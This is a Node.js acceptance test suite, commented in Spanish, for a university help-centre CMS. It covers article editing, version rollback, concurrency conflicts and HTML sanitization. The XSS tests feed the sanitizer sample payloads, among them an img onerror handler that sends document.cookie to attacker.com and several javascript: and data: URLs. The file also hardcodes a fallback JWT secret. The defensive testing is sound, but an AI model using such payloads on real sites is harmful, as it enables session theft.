/**
 * PRUEBAS DE ACEPTACIÓN INTEGRALES: CMS COMPLETO, EDICIÓN DE ARTÍCULOS Y VERSIONADO ÍNTEGRO
 * Fase 7/9 — Repositorio Nexo360
 *
 * Cubre los 16 criterios de aceptación obligatorios:
 * 1. Abrir un procedimiento con varios artículos.
 * 2. Editar un artículo.
 * 3. Guardar.
 * 4. Refrescar.
 * 5. Comprobar persistencia.
 * 6. Modificar un requisito sin perder artículos.
 * 7. Modificar un enlace sin perder instrucciones.
 * 8. Restaurar una versión anterior (rollback).
 * 9. Comprobar que artículos, enlaces y requisitos fueron restaurados íntegramente.
 * 10. Intentar una edición concurrente con versión desactualizada.
 * 11. Verificar detección de conflicto (HTTP 409 VERSION_CONFLICT).
 * 12. Intentar introducir HTML peligroso (XSS, script, onerror, javascript: URIs).
 * 13. Comprobar protección y neutralización de código malicioso.
 * 14. Confirmar que el HTML legítimo sigue funcionando (etiquetas p, strong, ul, li, enlaces seguros).
 * 15. Intentar modificar campos internos controlados por el servidor (version, versionHistory, procedureId, lastReviewedBy).
 * 16. Confirmar rechazo o eliminación segura de campos restringidos.
 */

const { test, describe, before } = require('node:test');
const assert = require('node:assert/strict');
const jwt = require('jsonwebtoken');
const mongoose = require('mongoose');
const app = require('../server');
const helpContentService = require('../services/helpContentService');
const authService = require('../services/authService');
const UserProfile = require('../models/UserProfile');
const { sanitizeBackendHtml, sanitizeArticles } = require('../utils/htmlSanitizer');

const JWT_SECRET = process.env.JWT_SECRET || 'nexo360_duoc_paedis_secret_key_wcag_2026';

function generateToken(user) {
  return jwt.sign(
    {
      id: user.id,
      email: user.email,
      role: user.role,
      permissions: user.permissions || [],
      tokenVersion: 0,
    },
    JWT_SECRET,
    { expiresIn: '1h', issuer: 'nexo360-api', audience: 'nexo360-client' }
  );
}

const ADMIN_ACTOR = {
  id: 'admin_fase7',
  email: 'admin.fase7@duoc.cl',
  fullName: 'Administrador Editorial Fase 7',
  role: 'admin',
  permissions: ['manage_help_content', 'full_access'],
};

function createHttpCallMock(expressApp) {
  return {
    async request(method, path, { headers = {}, body = null } = {}) {
      return new Promise((resolve) => {
        const normalizedHeaders = {};
        for (const [k, v] of Object.entries(headers)) {
          normalizedHeaders[k.toLowerCase()] = v;
        }

        const req = {
          method,
          url: path,
          headers: {
            host: 'localhost',
            'content-type': 'application/json',
            ...normalizedHeaders,
          },
          body: body || {},
        };

        let statusCode = 200;
        let responseBody = '';
        const resHeaders = {};

        const res = {
          statusCode: 200,
          setHeader(k, v) {
            resHeaders[k.toLowerCase()] = v;
          },
          getHeader(k) {
            return resHeaders[k.toLowerCase()];
          },
          status(code) {
            statusCode = code;
            this.statusCode = code;
            return this;
          },
          json(data) {
            this.setHeader('content-type', 'application/json');
            responseBody = JSON.stringify(data);
            this.end();
          },
          send(data) {
            responseBody = typeof data === 'object' ? JSON.stringify(data) : String(data);
            this.end();
          },
          end() {
            let parsed = responseBody;
            try {
              parsed = JSON.parse(responseBody);
            } catch {}
            resolve({
              statusCode,
              headers: resHeaders,
              body: parsed,
            });
          },
        };

        expressApp.handle(req, res, () => {
          resolve({ statusCode: 404, headers: resHeaders, body: { success: false, message: 'Not found' } });
        });
      });
    },
  };
}

describe('Fase 7/9: CMS Completo, Edición de Artículos y Versionado Íntegro', () => {
  const TEST_PROCEDURE_ID = 'tramite-fase7-articulos-test';

  before(async () => {
    authService.registerUser(ADMIN_ACTOR);
    if (mongoose.connection.readyState === 1) {
      try {
        await UserProfile.findOneAndUpdate(
          { email: ADMIN_ACTOR.email },
          {
            $set: {
              email: ADMIN_ACTOR.email,
              fullName: ADMIN_ACTOR.fullName,
              role: ADMIN_ACTOR.role,
              permissions: ADMIN_ACTOR.permissions,
              isBlocked: false,
              isActive: true,
              isRegisteredInDb: true,
              tokenVersion: 0,
            },
          },
          { upsert: true, returnDocument: 'after' }
        );
      } catch {}
    }
    await helpContentService.ensureSeedProcedures();

    // Crear trámite inicial para la suite de pruebas con múltiples artículos
    const initialDoc = {
      procedureId: TEST_PROCEDURE_ID,
      categoryKey: 'vida-academica',
      categoryTitle: 'Vida Académica',
      title: 'Procedimiento de Prueba Editorial Fase 7',
      description: 'Descripción inicial v1 para pruebas de aceptación editorial.',
      purpose: 'Evaluar mantenimiento completo de artículos, enlaces y versionado inmutable.',
      status: 'published',
      officialUrl: 'https://experienciavivo.duoc.cl/tramites/fase7-test',
      destinationPortal: 'Portal Experiencia Vivo Duoc',
      requirements: ['Cédula de identidad vigente', 'Matrícula regular activa'],
      documents: ['Formulario F-7 firmado', 'Comprobante arancelario'],
      steps: [
        'Paso 1: Acceder al portal de autoservicio',
        'Paso 2: Completar solicitud en línea',
        'Paso 3: Descargar certificado oficial',
      ],
      rawInstructions: 'Acceder al portal, completar la solicitud y descargar el certificado oficial emitido.',
      isPaedisPriority: true,
      paedisTip: 'Estudiantes PAEDIS cuentan con lector de pantalla y asistencia prioritaria.',
      estimatedDays: 2,
      articles: [
        {
          id: 'art-fase7-001',
          title: 'Guía Completa de Postulación 2026',
          summary: 'Resumen de la guía completa de postulación con plazos institucionales.',
          body: '<p>Este es el <strong>cuerpo legítimo</strong> del artículo 1.</p><ul><li>Plazo ordinario: Enero</li><li>Plazo extraordinario: Marzo</li></ul>',
          url: 'https://centroayuda.duoc.cl/hc/es-419/articles/art-001',
          externalLinks: [
            { text: 'Reglamento Académico', url: 'https://www.duoc.cl/reglamentos' },
          ],
        },
        {
          id: 'art-fase7-002',
          title: 'Preguntas y Casos Especiales',
          summary: 'Resuelve dudas frecuentes sobre excepciones de postulación.',
          body: '<p>Instrucciones para casos con <em>justificación médica</em> acreditada.</p>',
          url: 'https://centroayuda.duoc.cl/hc/es-419/articles/art-002',
          externalLinks: [],
        },
      ],
      faqs: [
        {
          question: '¿Qué costo tiene el trámite?',
          answer: 'Es gratuito para estudiantes regulares.',
          tags: ['aranceles', 'gratuidad'],
        },
      ],
      aliases: ['tramite fase 7', 'solicitud f7'],
      intentTags: ['fase7', 'articulos', 'academico'],
    };

    try {
      await helpContentService.createProcedure(initialDoc, ADMIN_ACTOR);
    } catch {
      // Si ya existía, continuar
    }
  });

  test('1. Abrir un procedimiento con varios artículos', async () => {
    const proc = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);
    assert.ok(proc, 'El trámite debe existir');
    assert.equal(proc.procedureId, TEST_PROCEDURE_ID);
    assert.ok(Array.isArray(proc.articles), 'El trámite debe tener arreglo de artículos');
    assert.equal(proc.articles.length, 2, 'Debe contener exactamente 2 artículos iniciales');
    assert.equal(proc.articles[0].id, 'art-fase7-001');
    assert.equal(proc.articles[1].id, 'art-fase7-002');
  });

  test('2, 3, 4, 5. Editar un artículo, guardar, refrescar y comprobar persistencia', async () => {
    const procBefore = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);
    const initialVersion = procBefore.version || 1;

    // Modificar el artículo 1 preservando su ID canónico
    const updatedArticles = [
      {
        id: 'art-fase7-001', // ID PRESERVADO
        title: 'Guía Completa de Postulación 2026 (Actualizada v2)',
        summary: 'Resumen actualizado con nuevos plazos del segundo semestre.',
        body: '<p>Cuerpo actualizado con <strong>nuevas fechas oficiales</strong>.</p>',
        url: procBefore.articles[0].url,
        externalLinks: [
          { text: 'Portal de Becas y Créditos', url: 'https://beneficios.duoc.cl' },
        ],
      },
      procBefore.articles[1], // Artículo 2 sin cambios
    ];

    const updated = await helpContentService.updateProcedure(
      TEST_PROCEDURE_ID,
      {
        articles: updatedArticles,
        changeSummary: 'Actualización editorial del artículo 1',
        expectedVersion: initialVersion,
      },
      ADMIN_ACTOR
    );

    assert.equal(updated.version, initialVersion + 1, 'La versión debe incrementarse');

    // Refrescar desde la fuente de datos
    const refreshed = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);
    assert.equal(refreshed.articles.length, 2, 'Deben persistir los 2 artículos');
    assert.equal(refreshed.articles[0].id, 'art-fase7-001', 'El ID canónico debe mantenerse intacto');
    assert.equal(refreshed.articles[0].title, 'Guía Completa de Postulación 2026 (Actualizada v2)');
    assert.equal(refreshed.articles[0].summary, 'Resumen actualizado con nuevos plazos del segundo semestre.');
    assert.ok(refreshed.articles[0].body.includes('nuevas fechas oficiales'));
    assert.equal(refreshed.articles[0].externalLinks[0].text, 'Portal de Becas y Créditos');
  });

  test('6. Modificar un requisito sin perder artículos', async () => {
    const beforeMod = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);
    const articlesCountBefore = beforeMod.articles.length;

    const updated = await helpContentService.updateProcedure(
      TEST_PROCEDURE_ID,
      {
        requirements: ['Cédula de identidad al día', 'Matrícula regular activa', 'Certificado DAE'],
        changeSummary: 'Se agrega requisito de Certificado DAE',
        expectedVersion: beforeMod.version,
      },
      ADMIN_ACTOR
    );

    assert.equal(updated.requirements.length, 3, 'Deben existir 3 requisitos');
    assert.equal(updated.articles.length, articlesCountBefore, 'Los artículos no deben haberse perdido');
    assert.equal(updated.articles[0].id, 'art-fase7-001');
  });

  test('7. Modificar un enlace sin perder instrucciones ni pasos', async () => {
    const beforeMod = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);
    const stepsCountBefore = beforeMod.steps.length;

    const updated = await helpContentService.updateProcedure(
      TEST_PROCEDURE_ID,
      {
        officialUrl: 'https://experienciavivo.duoc.cl/tramites/fase7-nueva-url',
        changeSummary: 'Actualización de URL oficial externa',
        expectedVersion: beforeMod.version,
      },
      ADMIN_ACTOR
    );

    assert.equal(updated.officialUrl, 'https://experienciavivo.duoc.cl/tramites/fase7-nueva-url');
    assert.equal(updated.steps.length, stepsCountBefore, 'Los pasos estructurados deben mantenerse intactos');
    assert.ok(updated.rawInstructions.includes('Acceder al portal'), 'Las instrucciones planas deben mantenerse intactas');
    assert.equal(updated.articles.length, 2, 'Los artículos deben mantenerse intactos');
  });

  test('8, 9. Restaurar una versión anterior y comprobar que artículos, enlaces y requisitos se restauraron', async () => {
    const beforeRollback = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);
    assert.ok(beforeRollback.versionHistory.length >= 3, 'Debe haber al menos 3 versiones previas en historial');

    // Revertir a la versión v1
    const rolledBack = await helpContentService.rollbackProcedureVersion(TEST_PROCEDURE_ID, 1, ADMIN_ACTOR);

    assert.ok(rolledBack.version > beforeRollback.version, 'El rollback debe registrar una nueva versión monótona');
    assert.equal(rolledBack.articles.length, 2, 'Los 2 artículos originales de v1 deben estar presentes');
    // En v1, el título del artículo 1 no tenía "(Actualizada v2)"
    assert.equal(rolledBack.articles[0].title, 'Guía Completa de Postulación 2026');
    assert.equal(rolledBack.requirements.length, 2, 'Los requisitos de v1 deben ser exactamente 2');
    assert.equal(rolledBack.officialUrl, 'https://experienciavivo.duoc.cl/tramites/fase7-test', 'La URL oficial de v1 debe haberse restaurado');
    assert.ok(rolledBack.versionHistory.length > beforeRollback.versionHistory.length, 'El historial anterior debe preservarse');
  });

  test('10, 11. Intentar una edición concurrente con versión desactualizada detecta conflicto (409 VERSION_CONFLICT)', async () => {
    const current = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);
    const staleVersion = current.version - 2; // Versión obsoleta deliberada

    await assert.rejects(
      async () => {
        await helpContentService.updateProcedure(
          TEST_PROCEDURE_ID,
          {
            title: 'Intento de sobreescritura concurrente conflictiva',
            expectedVersion: staleVersion,
          },
          ADMIN_ACTOR
        );
      },
      (err) => {
        assert.equal(err.status, 409, 'Debe emitir status HTTP 409 Conflict');
        assert.equal(err.code, 'VERSION_CONFLICT', 'Debe emitir código VERSION_CONFLICT');
        assert.ok(err.message.includes('Conflicto de concurrencia'), 'Mensaje debe explicar el conflicto de versión');
        return true;
      }
    );
  });

  test('12, 13. Intentar introducir HTML peligroso neutraliza XSS, scripts y manejadores de evento', async () => {
    const maliciousHtml = `
      <p>Párrafo editorial legítimo.</p>
      <script>alert("XSS ejecutado");</script>
      <img src="x" onerror="document.location='http://attacker.com?cookie='+document.cookie" />
      <a href="javascript:alert('malicioso')">Enlace malicioso</a>
      <div onclick="doBadThings()">Click me</div>
      <iframe src="https://phishing.site"></iframe>
    `;

    const sanitized = sanitizeBackendHtml(maliciousHtml);

    assert.ok(!sanitized.includes('<script>'), 'Debe neutralizar la etiqueta script');
    assert.ok(!sanitized.includes('alert("XSS ejecutado")'), 'Debe eliminar el código ejecutable de scripts');
    assert.ok(!sanitized.includes('onerror='), 'Debe neutralizar el manejador de eventos onerror');
    assert.ok(!sanitized.includes('onclick='), 'Debe neutralizar el manejador de eventos onclick');
    assert.ok(!sanitized.includes('javascript:'), 'Debe neutralizar URLs javascript:');
    assert.ok(!sanitized.includes('<iframe'), 'Debe neutralizar la etiqueta iframe');
    assert.ok(sanitized.includes('<p>Párrafo editorial legítimo.</p>'), 'Debe conservar el contenido legítimo');

    // Ahora probar a través del servicio editorial completo
    const current = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);
    const payloadWithMaliciousArticle = {
      articles: [
        {
          id: 'art-seguridad-xss',
          title: 'Artículo de Prueba de Seguridad',
          body: maliciousHtml,
          externalLinks: [{ text: 'Link seguro', url: 'https://duoc.cl' }],
        },
      ],
      changeSummary: 'Prueba de inyección HTML',
      expectedVersion: current.version,
    };

    const saved = await helpContentService.updateProcedure(TEST_PROCEDURE_ID, payloadWithMaliciousArticle, ADMIN_ACTOR);
    const savedArt = saved.articles.find((a) => a.id === 'art-seguridad-xss');
    assert.ok(savedArt, 'El artículo debe haberse guardado');
    assert.ok(!savedArt.body.includes('<script'), 'El body guardado no debe contener scripts');
    assert.ok(!savedArt.body.includes('onerror='), 'El body guardado no debe contener onerror');
    assert.ok(!savedArt.body.includes('javascript:'), 'El body guardado no debe contener javascript:');
  });

  test('14. Confirmar que el HTML legítimo sigue funcionando íntegramente', async () => {
    const legitimateHtml = `
      <h3>Guía Paso a Paso</h3>
      <p>Para postular a la <strong>Beca de Alimentación</strong>, sigue estos pasos:</p>
      <ul>
        <li>Ingresar a <a href="https://beneficios.duoc.cl">Portal de Beneficios</a>.</li>
        <li>Adjuntar comprobante de ingresos del grupo familiar.</li>
      </ul>
      <table>
        <thead><tr><th>Tipo</th><th>Plazo</th></tr></thead>
        <tbody><tr><td>Renovación</td><td>30 de Abril</td></tr></tbody>
      </table>
    `;

    const sanitized = sanitizeBackendHtml(legitimateHtml);
    assert.ok(sanitized.includes('<h3>Guía Paso a Paso</h3>'));
    assert.ok(sanitized.includes('<strong>Beca de Alimentación</strong>'));
    assert.ok(sanitized.includes('<ul>'));
    assert.ok(sanitized.includes('<li>Ingresar a'));
    assert.ok(sanitized.includes('<table>'));
    assert.ok(sanitized.includes('rel="noopener noreferrer"'), 'Los enlaces deben tener rel="noopener noreferrer"');
    assert.ok(sanitized.includes('target="_blank"'), 'Los enlaces deben abrir en nueva ventana');
  });

  test('15, 16. Intentar modificar campos internos desde la API elimina de forma segura esos campos', async () => {
    const current = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);
    const initialVersion = current.version;

    // Intentar sobreescribir campos controlados por el servidor
    const forgedPayload = {
      procedureId: 'hack-procedure-id',
      version: 9999, // Forzar salto de versión
      versionHistory: [], // Intentar borrar el historial
      lastReviewedBy: { email: 'hacker@malicious.com', name: 'Atacante' },
      createdAt: new Date('2020-01-01'),
      title: 'Título Modificado Legítimamente',
      changeSummary: 'Intento de sobreescritura de campos internos',
      expectedVersion: initialVersion,
    };

    const result = await helpContentService.updateProcedure(TEST_PROCEDURE_ID, forgedPayload, ADMIN_ACTOR);

    assert.equal(result.procedureId, TEST_PROCEDURE_ID, 'procedureId no debe poder ser modificado');
    assert.equal(result.version, initialVersion + 1, 'version debe ser exactamente +1 y no 9999');
    assert.ok(result.versionHistory.length >= 1, 'versionHistory no debe poder ser reseteado');
    assert.equal(result.lastReviewedBy.email, ADMIN_ACTOR.email, 'lastReviewedBy debe ser el actor autenticado del servidor');
    assert.equal(result.title, 'Título Modificado Legítimamente', 'Los campos permitidos sí deben actualizarse');
  });

  test('17. Integración HTTP: PUT /api/modules/admin/procedure/:id maneja artículos, sanitización y rechazo concurrente', async () => {
    const adminToken = generateToken(ADMIN_ACTOR);
    const { request } = createHttpCallMock(app);

    const current = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);

    // 1. Edición exitosa por HTTP
    const httpRes = await request('PUT', `/api/modules/admin/procedure/${TEST_PROCEDURE_ID}`, {
      headers: { Authorization: `Bearer ${adminToken}` },
      body: {
        title: 'Trámite Fase 7 HTTP Verificado',
        expectedVersion: current.version,
        articles: [
          {
            id: 'art-http-01',
            title: 'Artículo Creado por HTTP',
            body: '<p>Contenido vía HTTP con <strong>HTML seguro</strong>.<script>bad()</script></p>',
            externalLinks: [{ text: 'Portal Duoc', url: 'https://duoc.cl' }],
          },
        ],
        changeSummary: 'Actualización vía endpoint PUT',
      },
    });

    if (httpRes.statusCode !== 200) {
      console.log('HTTP Error details:', httpRes.body);
    }

    assert.equal(httpRes.statusCode, 200);
    assert.equal(httpRes.body.success, true);
    assert.equal(httpRes.body.data.articles.length, 1);
    assert.equal(httpRes.body.data.articles[0].id, 'art-http-01');
    assert.ok(!httpRes.body.data.articles[0].body.includes('<script>'), 'El HTML del artículo debe estar sanitizado');

    // 2. Conflicto concurrente por HTTP (misma versión esperada que ya fue consumida)
    const conflictRes = await request('PUT', `/api/modules/admin/procedure/${TEST_PROCEDURE_ID}`, {
      headers: { Authorization: `Bearer ${adminToken}` },
      body: {
        title: 'Segundo intento concurrente',
        expectedVersion: current.version, // Stale!
        changeSummary: 'Conflicto',
      },
    });

    assert.equal(conflictRes.statusCode, 409);
    assert.equal(conflictRes.body.success, false);
    assert.ok(conflictRes.body.message.includes('Conflicto de concurrencia'));
  });

  test('18. Ciclo de vida editorial de retiro de artículos (isWithdrawn): desaparece de consulta pública, persiste tras re-seed, y reactivación lo restaura sin perder historial', async () => {
    const current = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);

    // 1. Agregar 2 artículos iniciales
    const updatedWithTwo = await helpContentService.updateProcedure(
      TEST_PROCEDURE_ID,
      {
        expectedVersion: current.version,
        articles: [
          { id: 'art-visible-1', title: 'Artículo Activo 1', body: '<p>Contenido 1</p>', isWithdrawn: false },
          { id: 'art-withdrawn-2', title: 'Artículo a Retirar 2', body: '<p>Contenido 2</p>', isWithdrawn: false },
        ],
      },
      ADMIN_ACTOR
    );

    // Consulta pública inicial: ambos visibles
    const publicInitial = helpContentService.formatPublicSubmodule(updatedWithTwo);
    assert.equal(publicInitial.articles.length, 2);

    // 2. Retirar artículo 2 (isWithdrawn: true)
    const updatedWithdrawn = await helpContentService.updateProcedure(
      TEST_PROCEDURE_ID,
      {
        expectedVersion: updatedWithTwo.version,
        articles: [
          { id: 'art-visible-1', title: 'Artículo Activo 1', body: '<p>Contenido 1</p>', isWithdrawn: false },
          { id: 'art-withdrawn-2', title: 'Artículo a Retirar 2', body: '<p>Contenido 2</p>', isWithdrawn: true },
        ],
        changeSummary: 'Retiro editorial de artículo 2',
      },
      ADMIN_ACTOR
    );

    // Consulta pública: el artículo retirado DEBE desaparecer
    const publicAfterWithdraw = helpContentService.formatPublicSubmodule(updatedWithdrawn);
    assert.equal(publicAfterWithdraw.articles.length, 1);
    assert.equal(publicAfterWithdraw.articles[0].id, 'art-visible-1');

    // Panel admin: el artículo retirado sigue visible para auditoría y reactivación
    const adminAfterWithdraw = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);
    assert.equal(adminAfterWithdraw.articles.length, 2);
    assert.equal(adminAfterWithdraw.articles.find((a) => a.id === 'art-withdrawn-2').isWithdrawn, true);

    // 3. Simular reinicio / re-seed: ensureSeedProcedures NO debe reinsertar ni des-retirar el artículo
    await helpContentService.ensureSeedProcedures();
    const adminAfterReseed = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);
    assert.equal(adminAfterReseed.articles.find((a) => a.id === 'art-withdrawn-2').isWithdrawn, true);

    const publicAfterReseed = helpContentService.formatPublicSubmodule(adminAfterReseed);
    assert.equal(publicAfterReseed.articles.length, 1, 'Públicamente debe seguir retirado tras re-seed');

    // 4. Reactivar artículo (isWithdrawn: false)
    const reactivated = await helpContentService.updateProcedure(
      TEST_PROCEDURE_ID,
      {
        expectedVersion: adminAfterReseed.version,
        articles: [
          { id: 'art-visible-1', title: 'Artículo Activo 1', body: '<p>Contenido 1</p>', isWithdrawn: false },
          { id: 'art-withdrawn-2', title: 'Artículo Reactivado 2', body: '<p>Contenido 2 reactivado</p>', isWithdrawn: false },
        ],
        changeSummary: 'Reactivación de artículo 2',
      },
      ADMIN_ACTOR
    );

    const publicAfterReactivation = helpContentService.formatPublicSubmodule(reactivated);
    assert.equal(publicAfterReactivation.articles.length, 2, 'Debe reaparecer en la consulta pública');
    assert.ok(reactivated.versionHistory.length >= 3, 'El historial de versiones se debe preservar');
  });

  test('19. Sincronización de pasos editados: edición de steps se refleja directamente en instructions de la respuesta pública', async () => {
    const current = await helpContentService.getProcedureById(TEST_PROCEDURE_ID);

    const editedSteps = [
      { stepNumber: 1, title: 'Nuevo Paso A', instruction: 'Ingresar con credenciales institucionales.' },
      { stepNumber: 2, title: 'Nuevo Paso B', instruction: 'Confirmar solicitud en el módulo central.' },
    ];

    const updated = await helpContentService.updateProcedure(
      TEST_PROCEDURE_ID,
      {
        expectedVersion: current.version,
        steps: editedSteps,
        changeSummary: 'Actualización de pasos estructurados',
      },
      ADMIN_ACTOR
    );

    const publicSubmodule = helpContentService.formatPublicSubmodule(updated);
    assert.equal(publicSubmodule.steps.length, 2);
    assert.ok(publicSubmodule.instructions.includes('Nuevo Paso A'), 'instructions debe reflejar el paso A editado');
    assert.ok(publicSubmodule.instructions.includes('Nuevo Paso B'), 'instructions debe reflejar el paso B editado');
  });

  test('20. Validación de URLs en artículos: solo acepta protocolos seguros (https, http, mailto, /) y descarta javascript: o data:', () => {
    const { sanitizeArticles, isSafeEditorialUrl } = require('../utils/htmlSanitizer');

    assert.equal(isSafeEditorialUrl('https://duoc.cl'), true);
    assert.equal(isSafeEditorialUrl('http://duoc.cl'), true);
    assert.equal(isSafeEditorialUrl('mailto:ayuda@duoc.cl'), true);
    assert.equal(isSafeEditorialUrl('/tramites/vida-academica'), true);
    assert.equal(isSafeEditorialUrl('javascript:alert(1)'), false);
    assert.equal(isSafeEditorialUrl('data:text/html,<script>alert(1)</script>'), false);
    assert.equal(isSafeEditorialUrl('vbscript:msgbox'), false);

    const articles = [
      {
        id: 'art-url-test',
        title: 'Artículo con URLs',
        url: 'javascript:doEvil()',
        externalLinks: [
          { text: 'Enlace Bueno', url: 'https://duoc.cl' },
          { text: 'Enlace Malo', url: 'javascript:exploit()' },
          { text: 'Enlace Relativo', url: '/ayuda' },
        ],
      },
    ];

    const sanitized = sanitizeArticles(articles);
    assert.equal(sanitized[0].url, '', 'URL maliciosa en artículo debe ser vaciada');
    assert.equal(sanitized[0].externalLinks.length, 2, 'Solo deben conservarse enlaces con esquemas seguros');
    assert.equal(sanitized[0].externalLinks[0].url, 'https://duoc.cl');
    assert.equal(sanitized[0].externalLinks[1].url, '/ayuda');
  });
});
